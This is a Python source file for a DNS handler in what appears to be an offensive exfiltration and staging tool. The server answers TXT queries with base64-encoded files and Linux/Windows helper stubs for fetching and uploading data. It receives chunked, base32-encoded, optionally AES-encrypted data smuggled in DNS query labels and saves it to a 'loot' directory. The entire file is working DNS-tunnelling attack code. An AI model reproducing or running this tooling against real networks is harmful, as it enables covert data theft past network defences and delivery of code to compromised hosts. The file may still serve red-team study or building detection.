# protocols/dns.py
import os
import secrets
import socket
import time
import base64
import zlib
from datetime import datetime
from pathlib import Path
from string import Template

import dns.message
import dns.rrset
import dns.rdatatype
import dns.rdataclass
import dns.flags

from cryptography.hazmat.primitives.ciphers.aead import AESGCM
from cryptography.exceptions import InvalidTag

from .protocol_handler import ProtocolHandler
from .utils import derive_key, split_into_chunks

# DOS protection and limits
MAX_SESSIONS     = 20
SESSION_TIMEOUT  = 300  # seconds
MAX_PAYLOAD_SIZE = 100 * 1024 * 1024  # 100 MiB

# Load templates
TEMPLATE_DIR = Path(__file__).parent.parent / 'templates'
LSTUB   = Template((TEMPLATE_DIR / 'downloadhelper_linux.tpl').read_text())
WSTUB   = Template((TEMPLATE_DIR / 'downloadhelper_windows.tpl').read_text())
LUSTUB  = Template((TEMPLATE_DIR / 'uploadhelper_linux.tpl').read_text())
WUSTUB  = Template((TEMPLATE_DIR / 'uploadhelper_windows.tpl').read_text())

class DNSHandler(ProtocolHandler):
    NAME = 'dns'

    def __init__(self, config: dict):
        super().__init__(config)
        self.ip         = config.get('ip', '0.0.0.0')
        self.port       = config.get('port', 53)
        self.domain     = config['domain'].lower()
        self.file       = config.get('file')
        self.encrypt    = config.get('encrypt', False)
        self.key_str    = config.get('key')
        self.compress   = config.get('compress', False)
        self.usehelpers = config.get('helpers', False)
        self.debug      = config.get('debug', False)

        if self.encrypt and not self.key_str:
            self.key = secrets.token_bytes(32)
            self.key_str = self.key.hex()
        else:
            self.key = derive_key(self.key_str) if self.key_str else None

        self.txt_map      = {}
        self.download_ids = {}
        self.upload_ids   = {}
        self._prepare_txt_map()

    def _prepare_txt_map(self):
        chunks = []
        fid = None
        if self.file:
            data = Path(self.file).read_bytes()
            b64 = base64.b64encode(data).decode()
            chunks = split_into_chunks(b64, 255)
            fid = secrets.token_hex(2)
            for i, c in enumerate(chunks, 1):
                self.txt_map[(str(i), fid)] = c
            self.txt_map[(fid,)]     = chunks[0]
            self.txt_map[('0', fid)] = chunks[0]

        self.download_ids = {t: secrets.token_hex(2) for t in ['linux','windows']}
        self.upload_ids   = {t: secrets.token_hex(2) for t in ['linux','windows']}

        if self.usehelpers and chunks:
            for os_type in ['linux','windows']:
                did = self.download_ids[os_type]
                tpl = LSTUB if os_type == 'linux' else WSTUB
                stub = tpl.substitute(NUM_CHUNKS=len(chunks), FID=fid, DOMAIN=self.domain)
                b64stub = base64.b64encode(stub.encode()).decode()
                for idx, c in enumerate(split_into_chunks(b64stub,255),1):
                    self.txt_map[(str(idx), did)] = c
                self.txt_map[(did,)]     = b64stub
                self.txt_map[('0', did)] = b64stub

        if self.usehelpers:
            for os_type in ['linux','windows']:
                uid = self.upload_ids[os_type]
                tpl = LUSTUB if os_type == 'linux' else WUSTUB
                ustub = tpl.substitute(FID=fid, DOMAIN=self.domain)
                u64 = base64.b64encode(ustub.encode()).decode()
                for idx, c in enumerate(split_into_chunks(u64,255),1):
                    self.txt_map[(str(idx), uid)] = c
                self.txt_map[(uid,)]     = u64
                self.txt_map[('0', uid)] = u64

    def start(self):
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.bind((self.ip, self.port))
        print(f"[*] DNS listening on {self.ip}:{self.port} for {self.domain}")
        if self.key_str:
            if self.encrypt and not self.config.get('key'):
                print(f"[*] Generated AES key for DNS: {self.key_str}")
            else:
                print(f"[*] Using AES key for DNS: {self.key_str}")

        sessions = {}
        session_times = {}
        written = set()
        dom_labels = tuple(self.domain.split('.'))

        while True:
            data, addr = sock.recvfrom(512)
            if self.debug:
                print(f"[DEBUG] Packet from {addr}, {len(data)} bytes")
            try:
                msg = dns.message.from_wire(data)
                q   = msg.question[0]
                labels = [l.lower() for l in q.name.to_text().rstrip('.').split('.')]
                rtype  = q.rdtype
            except:
                continue

            if rtype == dns.rdatatype.TXT and tuple(labels[-len(dom_labels):]) == dom_labels:
                prefix = tuple(labels[:-len(dom_labels)])
                if prefix in self.txt_map:
                    resp = dns.message.make_response(msg)
                    resp.flags |= dns.flags.AA
                    for chunk in split_into_chunks(self.txt_map[prefix], 255):
                        rr = dns.rrset.from_text_list(q.name, 60,
                                                     dns.rdataclass.IN,
                                                     dns.rdatatype.TXT,
                                                     [f'"{chunk}"'])
                        resp.answer.append(rr)
                    sock.sendto(resp.to_wire(), addr)
                    continue

            if rtype not in (dns.rdatatype.TXT, dns.rdatatype.A):
                continue
            if tuple(labels[-len(dom_labels):]) != dom_labels or len(labels) < 3:
                continue

            sid, idx_s, chunk = labels[0], labels[1], labels[2]
            if sid in written:
                continue
            try:
                idx = int(idx_s)
            except:
                continue

            now = time.time()
            for s0, ts in list(session_times.items()):
                if now - ts > SESSION_TIMEOUT:
                    sessions.pop(s0, None)
                    session_times.pop(s0, None)

            if sid not in sessions and len(sessions) >= MAX_SESSIONS:
                continue
            if sid not in sessions:
                sessions[sid] = {}
                print(f"[INFO] New DNS session {sid} from {addr[0]}")
            session_times[sid] = now

            if idx in sessions[sid]:
                continue
            sessions[sid][idx] = chunk

            if chunk == 'eof':
                parts = "".join(sessions[sid][i] for i in sorted(sessions[sid]) if sessions[sid][i] != "eof")
                try:
                    raw = base64.b32decode(parts.upper() + '=' * ((8 - len(parts) % 8) % 8))
                except:
                    sessions.pop(sid, None)
                    session_times.pop(sid, None)
                    continue

                if self.key:
                    try:
                        raw = AESGCM(self.key).decrypt(raw[:12], raw[12:], None)
                    except (InvalidTag, ValueError):
                        sessions.pop(sid, None)
                        session_times.pop(sid, None)
                        continue

                if self.compress:
                    try:
                        raw = zlib.decompress(raw)
                    except:
                        pass

                outdir = 'loot'
                os.makedirs(outdir, exist_ok=True)
                ts = datetime.now().strftime('%Y%m%d%H%M%S')
                fname = os.path.join(outdir, f"dns.{sid}.{ts}.bin")
                Path(fname).write_bytes(raw)
                print(f"[INFO] Wrote {fname}")
                written.add(sid)
                sessions.pop(sid, None)
                session_times.pop(sid, None)